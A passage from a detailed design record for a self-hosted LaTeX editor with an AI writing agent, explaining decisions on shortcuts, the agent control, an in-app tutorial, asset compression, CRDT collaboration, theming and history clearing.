Super-A was asked for and is not available. On Linux the window manager takes
Super before the browser sees it; `Cmd/Ctrl-A` alone is Select All, which an
editor cannot give up; `Cmd/Ctrl-Shift-A` is Chrome's own tab search; and
`Cmd/Ctrl-/` is CodeMirror's toggle-comment, bound by `defaultKeymap`. **The
binding is `Cmd/Ctrl-Alt-A`**, which keeps the A, the part worth keeping,
and is free in both keymaps and both browsers. It is read from `event.code`
rather than `event.key`, because with Alt held macOS reports the character
the combination would type.

**Escape closes it from inside it, and never opens it.** Scoped rather than
global, and the first attempt was global: Escape is also how a keyboard gets
out of CodeMirror, where Tab indents rather than moving on, so a binding
that listened everywhere shut the panel every time somebody pressed Escape
to tab away from the editor, and the accessibility spec that tabs from the
editor to the composer caught it. Escape dismisses the thing you are in,
here as everywhere else in the app. The pairing with `Cmd/Ctrl-Alt-A` still
holds, because that shortcut leaves the caret in the composer.

Two things still have to be true. The tutorial and the context sheet own
Escape while they are open, and close themselves; the history panel, which
can be docked beside the editor and covers nothing there, answers it only
while the keyboard is inside it (§43). And a
popover *inside* the panel claims it by preventing the default: a claim not
visible synchronously, since window listeners run in the order they were
added and those components mount long after the shell, so the decision waits
a turn and then reads `defaultPrevented`.

### One way to the agent, floating in the corner

The agent used to be reached by two controls that were never both present: a
vertical strip at the right edge above 1400px, and a button in the editor's
tab row below it. That button lives inside the editor pane, which is hidden
when the source is folded away and when the preview has the window below
900px: **so in two ordinary layouts there was no way to reach the agent with
a mouse at all**, only `Cmd/Ctrl-Alt-A`. Both e2e cases now exist.

One control instead, in the shell rather than in any pane, in the same corner
whatever the layout is doing: a floating pill above the chat overlay's `z-30`
and below the tutorial's `z-40`, clear of the 26px preview footer and of the
centred toasts. It travels left by the panel's width when the panel is
docked, so the panel never covers the thing that closes it.

It carries the provider's mark rather than its name alone, drawn as geometry
rather than traced: a trademark reproduced badly from memory looks worse
than no logo, and the name is beside it either way. On the mark sits a state
dot fed by `thinking` and `awaitingPermission`. That dot earns its place:
*the agent is waiting for you to allow something* was invisible whenever the
panel was closed, which is precisely when it needed saying. It breathes
rather than spins: a turn can run for a minute, and something spinning for a
minute reads as an error long before it reads as progress.

*Revised, 19 September 2026, in the visual overhaul.* The pill no longer
floats in every layout. It shows in one state only: the column is an
overlay (below 1400 shell pixels) and is parked, when nothing else on
screen stands for it. While the column is open, in either form, its own
fold control closes it, and a second control for the same act was one more
thing to hold in mind; so the pill is not in the document then, and the
`right` offset that moved it aside by the panel's width is gone with it.
While the column is docked and folded, a `Collapsed` strip labelled Claude
stands at the right edge, as the Source and Preview strips stand for their
panes, and it carries the same state dot (`AgentStateDot`, exported from
`AgentButton.tsx`) so that *the agent is waiting for you* survives the
fold. `layout.spec.ts` pins the three states in one case. The three
screenshots under `docs/` were regenerated at the end of the overhaul and
show no pill, since the column is docked at their width.

*Revised again, 20 September 2026 (item 3.2a).* The page had never drawn
the pill in the new look, so it kept its bordered capsule through the
overhaul until the writer chose between the two on the page's "Deviations
to settle": "Use the new version. don't put in the shortcut. have the
windows and mac shortcuts appear as a tooltip on hover." So the pill is the
kit's card, 32 px on `--surface` with the float shadow and no border, the
provider's mark in the pen colour with the state dot on it, and the name at
`t-ui`; the shortcut, `⌘⌥A / Ctrl-Alt-A`, is the tooltip its `title` gives
on hover and what its `aria-label` says, not a hint on its face.
`layout.spec.ts` reads the face, the title in both forms, the radius, the
absent border and the height.

### The rail scrolls rather than pushing its panels out

Every expanded panel in the rail is `shrink-0`, which is right: a list
squeezed to two rows is worse than one you scroll to. But the column had no
answer for their natural heights adding up to more than the rail is tall, and
the lower ones were simply pushed out of the pane: on a fourteen-chapter
project at 700px, "What Claude reads" sat 184px below the bottom with no way
to scroll to it. The stack is now its own scroll container. `min-h-0` matters
as much as the overflow: a flex child will not scroll until it is allowed to
be shorter than its content.

### Reaching for the preview puts the overlay away

Below 1400px the panel lies over the preview, and the click that means "let me
read this" was leaving it covered. A `pointerdown` on the preview pane now
closes the overlay, `pointerdown` rather than `click` so it lands before the
preview header's own single/double-click timer and never turns a fold into a
mode change, and nothing is prevented, so the click still reaches the page.

Only when the panel is actually covering something. Docked, above 1400px,
clicking the preview does nothing to it: a panel that vanished on every click
into the document would be unusable.

While the specs for this were being written, the same double click that
enters reading mode was found to leave the project. The preview header shows
the project controls in place of its own label once the rail has folded away,
which in reading mode it always has, so the second half of the gesture landed
on "switch project". The controls moved to the right of the bar, beside the
fold chevron. The left of a header a writer double clicks has to stay inert.

### What the design review changed

Rendered at four widths in both themes and read against this document. Six
things it found, in the order they mattered.

**The auto-mode switch was never `--warn`, and turned `--hint` under the
pointer.** The icon carried `text-warn`, but `styles.css` is imported after
Tailwind and unlayered, so `.quiet { color: var(--ink-3) }` beats any colour
utility from `@layer utilities`. Worse, `.quiet:hover:not([data-tone])`
repainted it to `--hint` on hover: the one control that lowers the permission
fence turned the colour that means "safe and interactive" at the moment your
pointer reached it. The stylesheet's own comment names this exact failure for
a Delete control. The fix is the escape hatch already there: a new
`.quiet[data-tone="warn"]` beside `[data-tone="danger"]` and `[data-tone="on"]`,
and `data-tone` on the buttons instead of a utility class. Moving `.quiet`
into a layer would have fixed it and broken every other place the build
relies on that precedence.

**The two blocks that open above the composer were unreachable by keyboard.**
They render before the textarea and their triggers come after it, so Tab from
the trigger walked forward past them and never arrived. Both now take
`useDismiss` (which brings Escape and outside-press with it), move focus into
the block on open and hand it back on close. The new-conversation block
focuses "Keep this one" rather than "Start new": it ends a conversation, so
the default answer is no.

**Every section was a tab stop.** §10 records fixing precisely this for the
file tree, which is one stop with arrow keys rather than forty. The list now
does the same, with Home and End.

**An `\include` for a file that is not there did nothing, silently.** A
chapter not yet written is the normal state of a skeleton document, and a row
that hovers and answers nothing is worse than one that says so. Those rows
are drawn `--ink-3` and disabled, which also names the compile error coming
next.

**The preamble was heading the table of contents.** A dissertation's main.tex
loads `preamble/formatting` and `preamble/macros` with `\input` before
`\begin{document}`, so the outline opened with two rows of machinery. Includes
seen before the document begins are dropped, but only if the file begins one
at all: a chapter is included into something else and has no preamble to
separate, so everything it pulls in stays.

**Two spec deviations.** Rows were 24px against §4's 26, and indented by 11px
against §5's 13 -- which is the width of a lowercase *n* and the reason the
file tree indents the way it does. Both corrected, so the two lists in the
rail sit on one grid.

The caret row also took a `--surface-2` fill on top of its dot, which made it
the one row in the panel that did not answer the pointer. The dot carries it
alone, as this section said it should.

Left alone, deliberately: the model popover covers the composer while it is
open. Detaching it from its button to clear a half-written question would
read as a floating panel rather than a menu, and the draft is still there
when it closes. And folding Files takes the file actions with it, which is
the reachability hole `FileTree` argues against -- but the fold is explicit,
one click reverses it, and the alternative was to drop the panel header the
rail's whole new idiom rests on.

The rail's fold button still says "Fold the file list away" though the rail
now holds six panels. Renaming it collided with the agent panel's own "Fold
this panel away", which two specs address by name, and every unique
alternative left the button and the strip it folds into ("Show files")
reading as a mismatched pair. The file list is still the bulk of what is
there.

## 20. A tutorial that can be read while you use the thing it describes

The app explains itself well in places, the status strip names the first
error in English, the git panel offers a repository before you ask, the
welcome message says what the agent is for, but none of that adds up to an
answer to "what is this and how do I use it". `docs/first-session.md` is
that answer and it is not reachable from the app, which over Tailscale may
be running on a machine the reader does not have the repository on.

### It is a sheet, and it does not dismiss

The shape was the whole design question. Every dialog in this app is a small
anchored card, 248 to 320 px, and each one closes on an outside press. A
tutorial with eleven sections and six figures is an order of magnitude more
content than anything the app shows at once.

**A right-hand sheet, 380 px, full height, over the preview.** `History` is
the precedent: it is the one existing surface that is a full-height sheet
*and* the one surface that does not call `useDismiss`, so it stays open
while you click around the editor. That second property is the whole reason
it is the right model here. A tutorial whose third section says *"a single
click on a pane's header folds that pane away"* and then closes the instant
you try it is worse than no tutorial.

380 rather than History's 264 because body text at 13/20 inside 356 px of
measure is about 58 characters, inside §3's 68ch ceiling; at 264 the measure
is 40ch and a figure would be 240 px wide, below legibility for anything
containing interface text.

It never docks, and that is arithmetic rather than taste. At the 1400 px
breakpoint the rail and the agent already take 620 px, leaving 780 for an
editor and preview whose minimums total 740. A docked tutorial column would
need a window around 1800 px before it fit, so the flag would be dead code
at every width most people run.

It covers the preview because the preview is the one pane no section asks
you to touch: the rail's panel headers, the tab strip's empty run, the
gutter, the status strip, the composer's icon row and the git footer all
stay visible behind it. Below 1400 px the agent is itself an overlay over
the preview, so opening the tutorial puts it away, the same handoff, for
the same reason, that the preview pane already performs on a pointer press.
Closing the tutorial does not bring the agent back; `⌘⌥A` does, and the
tutorial's own shortcut table names that key two sections away.

Rejected, each for a reason particular to this app: a **centred modal**,
because §5 reserves modals for surfaces that are the whole of what you are
doing, and a tutorial about the layout is the opposite: it would cover the tab
strip, gutter and status strip that half the content points at; a **new
`view`**, because it would unmount the editor and throw away the layout the
reader is being taught about; a **rail panel**, because the rail auto-collapses
below 1100 px and cannot describe itself while covering itself; **disclosure
inside the settings**, because those are dismissed by an outside press, so the
first attempt to try a gesture would close them.

### One scrolling document, and an index one click from it

This is reference material as much as a first read, and both uses are served
by a single scrolling document ordered by when you meet each thing.

The index above it used to be a fixed block of every section. **That
arrangement set its own tripwire and then walked past it twice.** The
paragraph here said: "Nine rows at 26 px is what makes the block fixed
rather than scrolling, and a tenth section is the practical signal to cut
one instead." There are eleven sections. Nobody cut anything and nobody
re-read this, so 290 px of a 380 px sheet, a third of the surface, above
the fold, permanently, was an index of places a first-time reader has not
been yet.

It is one 30 px row now, and it does two jobs at once. Closed, it names the
section you are in, which is the other thing the old block did badly: the
mark was a 4 px dot at the end of a row, on the far side of the sheet from
the words it marked. Open, it is the same list it always was, and choosing
from it closes it again, because you asked to be somewhere rather than to
have a list.

**Still not an accordion**, and the distinction is the whole reason this is
allowed. What collapses is the index, not the document: every section stays
expanded, so Ctrl-F still finds every word, and the only text hidden by the
closed state is a list of links whose words are also the headings they point
at. Collapsing the *sections* would still be wrong for exactly the reason
recorded here before.

The row you are in is marked with a 2 px leading bar in `--pen`, which is
what the file tree, the history panel, the diagnostics list and the folder
chooser all use to say "this one", §19's argument against a fill still
holds and the bar was always the app's answer to it. One tab stop with arrow
keys, not eleven, for the reason §10 and §19 both give; opening the index
puts the caret on the section you are in, so the first arrow moves from where
you are.

**And the sections are numbered.** `Section`'s docstring has called them "one
numbered part of the tutorial" since it was written and nothing was numbered.
A number is only worth drawing when the thing really is a sequence, and this
one is: read top to bottom the first time, dipped into afterwards, which is
the shape a number serves. It also gives the closed row something exact to
say.

**Each section leads with the sentence it would give if it could give only
one**, set in `--ink` where the rest of the prose is `--ink-2`. Eleven
sections of three or four undifferentiated paragraphs in a 380 px column is a
wall; eleven leads is a page a reader can skim for the answer they came for.
It is the first paragraph promoted rather than a summary written on top of
one, a section whose opening sentence cannot carry it wants rewriting rather
than labelling.

### Figures

Six, in both themes, and the selection rule is what keeps it to six: **a
screenshot earns its place only if it shows an unlabelled target you cannot
otherwise point at, or a state that is not currently on screen.** The reader
is inside the app, so a picture of something visible and already labelled is
the least informative figure there is. That rule cuts the obvious first idea
: there is no overview shot of the four panes, because the reader is looking
at them.

What survives: the tab strip's empty run (invisible by definition), the
errors drawer (a state you cannot conjure without breaking your document),
an edit chip opened to its diff, a permission card, the composer's row of
unlabelled buttons, and the git card that is set aside once dismissed.

`prefers-color-scheme` is the wrong test for choosing between them. §2 is
explicit that the theme here is *"authored and chosen, not inherited"* and
stamped on the root; `e2e/shots/hero.spec.ts` already carries the scar from
assuming otherwise. The figures read `data-theme` and follow the
`APPEARANCE_CHANGED` event, so switching theme with the sheet open moves
them in the same frame as everything else.

Every figure carries `width` and `height` so nothing reflows as images
arrive, its caption says what to look for, and its alt text says what the
picture is, they are not the same sentence.

**The figures are generated, not cropped by hand**, by `e2e/shots/tutorial.spec.ts`
and regenerated with one command:

```
cd e2e && node_modules/.bin/playwright test --config shots.config.ts tutorial.spec.ts
```

This document's opening rule is that the build and the specification may not
drift silently. A hand-made screenshot of an interface that has since moved
on is exactly that drift, in the one surface whose entire purpose is to
describe the build.

### Cost

Both surfaces are `React.lazy`, as `Pdf` already is. The initial chunk grew
**1.6 kB**, two `lazy()` calls, two buttons and two booleans, against a
760 kB budget; the tutorial itself is a 25 kB chunk and the guide a 2 kB one,
neither fetched until opened.

One deviation from the plan, recorded rather than hidden: four of the
figures are under Vite's 4 kB inlining threshold and are therefore base64 in
the tutorial chunk rather than separate files. The intent of the rule was to
keep images out of what a first visit downloads, and that is satisfied,
they are inside a chunk nobody fetches unless they open the tutorial. Raising
`assetsInlineLimit` to zero would have changed asset handling for the whole
app to tidy 12 kB inside a lazy chunk.

### The projects screen gets a different, smaller thing

A question mark left of the cog, wearing the cog's own chrome so the two
read as a pair, opening a 320 px popover in the `PapersChooser` idiom. It
*does* call `useDismiss`: nothing behind it needs trying mid-read, and a
card that follows you around the project list is what that hook exists to
prevent. Revised in §44: the pair stands at the foot of the projects rail
now, and the card is placed by `placeMenu` rather than drawn under its
button, since under the foot of a rail is below the window.

Ten labelled lines and no figures at all: every one of them describes
something visible behind the card, which is the figure rule applied
honestly. They move with the screen: when the row actions came to appear
on hover, the Zip and PDF line said so; when a long list got its filter,
it got a line; and the line about a folder that is gone names `Find it…`
and the rejoin, which it had gone on describing as "remove the row, then
point at the new location" for some time after the row stopped needing
that. The two surfaces therefore share their type scale and their
`Section`/`Keys` primitives but not their component: they differ in width,
fill, radius, positioning, focus behaviour, dismissal and whether they carry
images, and a `variant` prop switching all six would be two components
wearing one name.

### Nothing is remembered, and it never opens itself

No stored progress, no scroll restoration, no auto-open on first run. §4
already refused an auto-opening drawer in a passage written about exactly
this temptation, and the app does first-run orientation where it belongs,
`welcome.ts` puts three paragraphs and three buttons in an agent panel with no
conversation yet. A tutorial opening on top of that would be two welcomes
competing for the same thirty seconds. Reopening lands at the top rather
than where you left off, because somebody reopening it is asking a different
question from the one that closed it.

### What was left out, and one thing that was found

Installing, the token in the URL and the `.nexttex/` directory tree stay in
the README and `first-session.md`: the reader is inside a running app, so
the first two describe a problem they do not have.

**Choosing the agent could not be documented, because at the time it could
not be done.** `api.chooseProvider` was reachable only from `SignIn`, which
mounts only when the agent is not yet configured or the session has expired,
so once Claude, OpenAI or "on my own" had been chosen there was no control
anywhere, not in the settings card and not on the projects screen, for
changing it. The tutorial therefore explained how the agent *behaves* and
pointed at the README for how it was chosen. It was written down here as a
missing control rather than a documentation gap, because papering over it in
a tutorial would have been the wrong fix.

**It was built afterwards, and this paragraph is kept for the reason it was
written rather than deleted.** `18cc6af` gave the sign-in screen a way out
that is not a choice, so the screen that chooses an agent can be left
without choosing one. `550509d` then put the route on both screens and named
it after what it does rather than after the state it reports: the settings
sheet carries a `Writing agent: <name>` row whose action is `Change`, or
`Writing agent: not set up` with `Set up` where there is none, and the
projects screen carries the same route in its own chrome beside the cog,
showing which agent it is. The tutorial says you can change it later, and
names the settings route.

## 21. The bundle is compressed once, not on every request

The server was sending 750 kB of JavaScript uncompressed. The obvious fix is
`GZipMiddleware`, and it is the wrong one.

Measured on the real bundle, over a real socket:

| | latency | over the wire |
|---|---|---|
| no compression | 2.3 ms | 750.2 kB |
| gzip middleware, level 9 (Starlette's default) | 40.7 ms | 236.2 kB |
| gzip middleware, level 5 | 22.4 ms | 238.9 kB |
| gzip middleware, level 1 | 11.3 ms | 280.0 kB |
| **precompressed brotli** | **1.6 ms** | **202.2 kB** |

Compressing per request costs about 38 ms of CPU before the first byte
moves, every time. Over loopback that is twenty times the latency of doing
nothing, paid by exactly the people whose link never needed the help. The
crossover is around 100 Mbit/s: below it the smaller transfer pays for the
CPU, above it you are buying nothing with real time. A self-hosted editor
is run on localhost as often as over Tailscale, so no single compression
level is right for both.

Compressing at build time removes the choice rather than splitting it.
`npm run build` writes `.br` and `.gz` beside each asset and
`PrecompressedStatic` hands over whichever the browser asked for. It is
*faster than sending the file uncompressed* -- 1.6 ms against 2.3 -- because
there is less of it to read and write, and it is smaller than anything
worth computing per request.

**Brotli rather than zstd**, on the measurements rather than by reputation:
at build time brotli quality 11 gets the bundle to 202.2 kB where zstd 19
manages 210.5 kB, and brotli has been in every browser for years while zstd
is still missing from Safari. It loses on both size and reach, so there was
no case for it.

The whole thing costs no dependency at either end. Node's `zlib` has brotli
built in, so the compressor is a build step nobody has to install; the
server only reads bytes off disk, so no runtime package either. That
mattered more than it might elsewhere: this is software other people
install, and a mandatory native dependency to save 34 kB would have been a
poor bargain.

Two details that are easy to get wrong and are covered by tests. The
compressed copy is served with the content type of *what it decompresses
to*: a browser handed `application/gzip` downloads the file instead of
running it. And `Vary: Accept-Encoding` goes on every response including
the uncompressed one, or a cache between the browser and here can hand a
brotli body to a client that never asked for one.

## 22. Two people, one file, and the refusal that had to go

This section reverses a decision the app was built around. §"The bugs that
mattered" records that two windows on one project destroyed each other's
work, and the fix: a save carries a tag for what the browser last agreed the
file said, and is *refused* when the file has moved on. That was the right
answer to the problem it was given. It is the wrong answer to a different
one, and this is a record of the difference and of what was deleted.

**Refusing is right when one writer is stale, and wrong when two are
current.** Two tabs belonging to one person are a mistake to be caught: one
of them is behind and its owner does not know. Two people typing at the same
moment are not a mistake at all, and a banner asking which copy survives is
asking somebody to throw away work that nothing was wrong with. No amount of
improving the refusal turns it into an answer for the second case, because
the refusal *is* the answer for the first.

So a file is a CRDT, what is on disk is a projection of it, and the tag, the
banner, `resolveConflict`, the closing-tab beacon and the dirty dot are all
gone. It is worth being clear that this is a deletion and not an addition:
the conflict machinery existed to handle a class of event that no longer
occurs, and leaving it in place beside a merge would have been two answers to
one question.

### Every project, not only the shared ones

The tempting version is to keep the old path for a project nobody has shared
and use documents only when they are needed. That is two save paths with two
conflict semantics and two sets of tests, and the rare one is the untested
one. It is also a worse product: two tabs of your own stop being able to
fight on the day this lands, whether or not anybody else is involved.

### One document per file, not one per project

A project's manifest is one document; each text file is another. One document
for the whole project is the obvious shape and it fails on the first screen:
a two-megabyte thesis with a year of tombstones behind it would be a
multi-megabyte download every time the project opened, and the browser needs
the file you are editing, not all forty. It would also break remote cursors,
because a `y-codemirror.next` relative position only decodes against the
document it was made in.

### Keyed by file id, and where that id comes from

Rename a chapter on one machine while somebody is typing into it on another,
and the text has to land in the same document regardless. So the manifest is
keyed by an id and a path is a *property* of a file.

For a path the manifest has never seen, that id is `history.slug_for(path)`,
the sha16 the version log was keyed by until the backlog run, and is keyed
by the file id since; §36 records the rekey and the one migration it took.

### Presence for display, focus for the agent

Awareness carries cursors, and it would have been easy to make the agent's
"here" and "this" read from it too. That was rejected: it couples the agent
to a JavaScript wire encoding that would then have to be re-implemented in
Python and kept in step for ever. `session.presence` stays a plain dictionary
fed by the editor, and it answers only for *local* clients -- a collaborator
in another time zone must never be able to change what "this paragraph"
means to your agent.

Awareness itself did end up being parsed on the server, for a different and
narrower reason: see the ghost, below.

### What the tests had to be rewritten to say

`tests/api/test_two_tabs.py` and `e2e/specs/two-tabs.spec.ts` were the specs
for the refusal, and inverting them is the honest record of the change: the
test that asserted a stale tab is turned away now asserts that both edits
survive and nobody is asked anything. The browser specs also stopped waiting
for a `PUT /file` response, because there is no save request to wait for; they
poll the file instead, which is what they were using the response as a
stand-in for.

### Five things that cost an hour each

Written down because none of them is discoverable from the outside, and four
of the five fail silently.

**`doc["text"]` returns `None`** for a root type that arrived through
`apply_update` rather than through assignment -- so a document read back from
disk looks empty to anything that indexes it, with no error anywhere.
`doc.get(name, type=T)` answers correctly, and `_root` in `store.py` exists
for this alone.

**An observer runs inside the transaction that fired it**, and pycrdt refuses
a nested one. So nothing in an observer may read the document: persistence is
handed the update bytes rather than deriving them, compaction waits for a
path with no transaction open, and scheduling a write never writes. The error
when this is got wrong -- "Already mutably borrowed" -- names neither the
observer nor the read.

**A joiner asked for no files.** The first version of `send_documents`
offered the documents this install had *open*, and a joiner has none open, so
it received an empty project while the handshake, the membership and the
connection all looked perfectly healthy.

**A collaborator who closed their window stayed for thirty seconds**, caret
and all. y-protocols drops a silent peer after `outdatedTimeout`, which is a
module constant and cannot be lowered. The first design relayed awareness
unread, on the principle that the server should not re-implement somebody
else's wire format; that principle survives, but the conclusion did not,
because pycrdt already implements it. The server keeps an `Awareness` of its
own and says who has gone the moment their socket closes.

**Starlette's HTTP middleware does not run for the websocket scope.** The
check that guards the other ninety routes does not guard the sync route, and
a version of it that forgot would hand every document in every open project
to anyone who could reach the port while looking, on screen, exactly like a
version that did not. `authorise_socket` is called in the handler body and
there is a test whose only job is to notice if it stops being.

### The bundle

`bundle.initial_kb` was 770.3 before any of this and is 773.1 after it,
against a budget of 775 -- which is not free, and is not the whole cost
either. Yjs, `y-protocols` and `y-codemirror.next` are a 102 kB chunk that
`bench.py` does not count, because it counts the entry script and this is
imported when a file is opened. The honest number is that a first
*interaction* got about fifty kilobytes heavier and the first *paint* got
three heavier, and the second is the one the budget is about.

### What is deliberately not solved

Two agents editing the same paragraph at once converge syntactically and not
semantically: the text will be valid LaTeX and may not be sensible prose.
That is still true of two installs typing into one paragraph while both are
connected, and it stopped being true of two that wrote it apart when
section 88 made the paragraph the unit of an offline merge.

`git pull` replaces a whole file, so it wins against a collaborator's
untouched paragraphs in the same file. Committing and pushing are safe; the
documentation says to pull between sessions rather than during one.

Retention is per peer. Two collaborators may hold different depths of the
same file's history, because thinning is a decision about a local disk. It
syncs by a mark that only moves forward, a set difference would re-offer
every record that thinning had just dropped, for ever, and §26 says what
that mark is now, which is not what it was when this was written.

Relaying inherits that. Where a third install receives somebody's history
through a peer rather than from them directly, it receives the depth that
peer kept, not the depth the author kept. It is the same answer one hop out,
and it is why a collaborator's version can be listed on one machine and not
on another without either of them being wrong.

And a collaborator who never reconnects takes their intermediate states with
them. A projection made from somebody else's typing no longer records a
version of its own, see §26, so the states between their last sync and
their disappearance exist only on their machine. The window is the sync
latency, which is seconds.

And removing a collaborator disconnects them without retracting anything.
There is no owner, so there is no authority that could rotate a key, and a
button that looked like revocation and was not would be worse than no button.
The sentence saying so is next to the button and not in a footnote. The
removed install is told once, by the tombstone itself, and stops; §38 says
how, and why a refusal at another peer's door is deliberately not the same
signal.

## 23. A page you can choose, and furniture you cannot

Two axes were added to the theming in one pass, and the second one found
bugs in the first that no amount of looking would have.

### The light theme was a cloud

Four surfaces five L\* apart, all of them light, with the frame only five
points below the panes. The result was one grey field divided by hairlines:
the rail, the editor, the agent column and the surround read as the same
object, and the typeset page, which §1 says is the point of the whole
palette, was no brighter than the panes beside it. The writer's own words
for it were that it looked "completely light everywhere, like a cloud", and
that there should be contrast between the panes and the things in front of
them.

The answer is *furniture*. The rail, the agent column, the status strip, the
diagnostics drawer, the folded rail's spine and every floating card take the
**dark** palette while the theme is light. The editor and the preview stay
light, so the light theme is now a lit editor and a lit page set into dark
furniture.

The mechanism is one selector added to the dark block:

```css
:root[data-theme="dark"],
.nx-furniture,
.nx-theme-dark { ... }
```

and nothing else. The furniture selector was keyed on the light root at
first; §32 made it the bare class, because furniture is dark in every
shell and the keyed form missed a card inside a lit editor under a dark
root. This works because `@theme inline` keeps the `var()`
indirection inside every compiled Tailwind utility, `bg-surface` in the
bundle is `background-color: var(--surface)`, so a container that
redeclares the palette repaints everything inside it with no component
changes at all.

**Why not a third palette, or a layer of `--chrome-*` tokens.** Both were
considered and both are worse for the same reason. A third palette is three
dozen values that have to be authored, measured, and then kept in step; §2
records twice what happens when two copies of a palette are free to drift.
A `--chrome-*` layer doubles the token count, gives every component a second
vocabulary to choose between, and creates a whole matrix of pairs, `--pen`
on `--chrome-2`, `--error` on `--chrome`, that `contrast.test.ts` has no
curated entries for. Reusing the dark palette creates **zero** new pairs:
every pair already certified for dark holds verbatim.

The new selector goes *before* `.nx-theme-dark`, because `contrast.test.ts`
finds the block by searching for the literal string `.nx-theme-dark {`, and
a selector appended after that one would take the brace with it.

### Three papers for the editor page

`editorTheme` was `match | light | dark`, and "light" meant the proofing
grey. That is the right ground for judging a page and the wrong one for
somebody who has composed on white for twenty years. There are now six
grounds: `match`, `light` (the proofing grey), `white`, `warm`, `cool` and
`dark`. `white` is exactly `#FFFFFF`, because that was the request, and a
near-white pretending to be white is worse than either.

They are **not** three more palettes. Each is applied together with
`.nx-theme-light`, which supplies the inks, the five accents and the five
syntax hues, and moves only the four surfaces upward. That is what makes the
syntax highlighting come with them instead of having to be redrawn, and it
is why `contrast.test.ts` composes them (`{...LIGHT, ...paper}`) rather than
measuring four hexes in isolation.

Two tokens move with the surfaces, and both move opposite to the obvious
direction.

*Revised in the visual overhaul, 19 September 2026.* The six grounds are
two: `match`, the theme's own, and `white`, the same `#FFFFFF` PDF.js paints
the typeset page in. The proofing grey and the dark surface as choices in
the other theme, and the warm and cool whites, went at the writer's request:
shades of white were more to hold in mind than they were worth, and the
settings row is a two-way choice. A stored value naming a retired ground
reads as `match`; `.nx-theme-warm` and `.nx-theme-cool` left the stylesheet
and `contrast.test.ts`'s list. What follows is kept for the arithmetic,
which still holds for the one paper.

**`--ink-3` gets louder on a brighter page, not fainter.** It measures
6.2:1 on the proofing grey and 7.9:1 on white. Left alone, a comment would
have outranked the prose it annotates, so the papers lift it back to roughly
the weight it was chosen for. This is the only ink they touch: `--ink` and
`--ink-2` merely gain contrast, which is never a fault.

**`--line` is the one thing that genuinely weakens**, and not because of the
ink. It is `color-mix(in oklab, var(--ink-3) 55%, transparent)`: an alpha
mix, so what shows is 55% of the ink over 45% of the ground. Brighten the
ground *and* lighten the ink and the hairline moves two steps toward the
page, taking the gutter rule and the search panel's borders with it. The
papers mix it at 68% to stand still.

### The three bugs the furniture found

**`--on-pen`.** A filled `--pen` button decided its label colour with
`:root[data-theme="dark"] .pen-button { color: var(--surround) }`, it asked
the *root* what theme it was. That is the wrong question inside a subtree,
and it was already latently wrong for a `.nx-theme-dark` editor. The moment
the agent column became furniture it went actively wrong: Send in the light
theme would have been white on `#C988E7` at 2.6:1, in the one control the
agent's entire colour reservation exists for. It is a token now, written as
a literal hex in every palette so the contrast test's regex captures it, and
the selector is gone. This is the `--on-accent` idea from NexusQC, and it
earned its place here for exactly the reason it earned it there.

**Colour inherits as a value, not as the variable.** The project name, the
agent column's heading and several buttons went invisible the instant the
furniture arrived. `color` inherits *resolved*: `body` computes its colour
from the light `--ink` once, and every descendant inherits that dark grey
even inside a subtree that has since redeclared `--ink` for a dark ground.
One line, `.nx-furniture { color: var(--ink) }`, retires the whole class
of it. Anything else handed a palette by a class needs the same line.

*Reversed in the visual overhaul, 19 September 2026.* The furniture selector
and the class are gone from the stylesheet and from every mount; the light
theme is light throughout, and the reasoning is appended to §1. What this
section keeps as a record is the rule that a subtree handed a palette by a
class restates its ink, which the kit's `nx-theme-light` and `nx-theme-dark`
classes still obey.

**`theme-color` was the wrong token.** The meta tag declared `#121614`, the
dark theme's `--surface`, in both themes. The browser paints its own chrome
with it, so it should be the app's outermost ground and it should follow the
theme. The pre-paint script sets it now.

### The editor ground is offered as a colour

The Settings card used a `Choice` row of words, and words were the problem:
"Light" in that row and "Light" in the Theme row directly above it meant two
different things, which is why every button in a `Choice` carries its group's
name in its accessibility label. Six grounds could not have survived that.

They are swatches, and each is painted by putting the app's own palette class
on the fill and filling with `var(--surface)`. There is no list of preview
hexes here to go stale, the swatch *is* the token. `Match` is drawn as both
palettes at once, split down the middle, because that is what it means, and
a caption names the current choice so the row reads as a sentence rather than
as six grey rectangles to guess between.

*Reversed in the visual overhaul, 19 September 2026.* With two grounds left,
"Theme" and "White" are two words that mean one thing each, so the row is a
`Choice` again and the swatches are gone. The problem this section solved
was six choices, and the answer the writer chose was fewer of them.

## 24. Clearing a file's history, and one registry for what a file is

### Clearing

`DELETE /api/projects/{id}/history?path=` throws away every stored version of
one file. It is the only destructive operation in the history store, so what
it must *not* do is the whole design.

Blobs are content-addressed and therefore shared: with the file's own past,
with any other file that happens to hold identical bytes, and with the final
version recorded for something now sitting in the trash. Nothing in the route
unlinks a blob by name. It drops one log with `History.forget`, then lets
`History.collect` sweep whatever no *remaining* log points at. The
collector's one-hour grace exists to stop it racing a `record` that has
written a blob and not yet its line, so a version made in the last hour
survives the call and goes on the next one, which is why the interface says
disk comes back "within the hour" and must not promise sooner.

The order is forget, re-seed, collect. Collecting first would unlink the blob
holding the file's current contents and the re-seed would immediately write
it back: harmless, but it makes the reported figure a lie.

The re-seed is a floor. Without it the file has no past at all, the panel is
empty, and the next edit has nothing to diff against. It is recorded as
`create`, which is in `PERMANENT_OPS` and therefore never thinned.

**The working file is untouched**, by construction: `forget` only removes
`log/<slug>.jsonl` and the `paths.json` entry, and nothing else in the route
opens the file except to read it for the marker. The confirmation says so
before it says anything else, because "delete version history" beside a file
reads a great deal like "delete the file".

**A peer's copy is not purged, and nothing is sent to say it was.** What a
collaborator keeps of this file is on their disk, and §22 already treats two
collaborators holding different depths of one file's history as correct
rather than as a fault. One person's decision about their own disk space
must not reach into somebody else's copy; the confirmation says as much, on
a shared project only, for the same reason the sentence about removing a
collaborator sits beside that button rather than in the documentation.

What keeps it cleared is a **floor**, left behind in `paths.json` by
`History.forget` and enforced by `History.absorb`, which refuses any arriving
record at or below it. Per author, not one number for the file: a single
floor taken across everybody is whatever the furthest-ahead clock in the
project says, and a collaborator with an accurate clock would then have
their next records dropped on arrival until real time caught up with a
stranger's machine. Per author, the comparison only ever puts one machine's
clock against its own. The boundary is fuzzy by the skew between the two,
which is the accepted cost.

The paragraph that stood here recorded a known gap: that sync cursors were
indices into a peer's own contribution list, so a purge left the list at
length one while a collaborator's cursor sat at N. That was true, and it was
narrower than the truth. §26 replaces it.

### One registry for what a file is

There were four answers to "what kind of thing is this file", and they
disagreed. `project.py` has `TEXT_SUFFIXES` and `IMAGE_SUFFIXES`; the
frontend had a `RENDERABLE` set that excluded `.pdf`; `History.tsx` had a
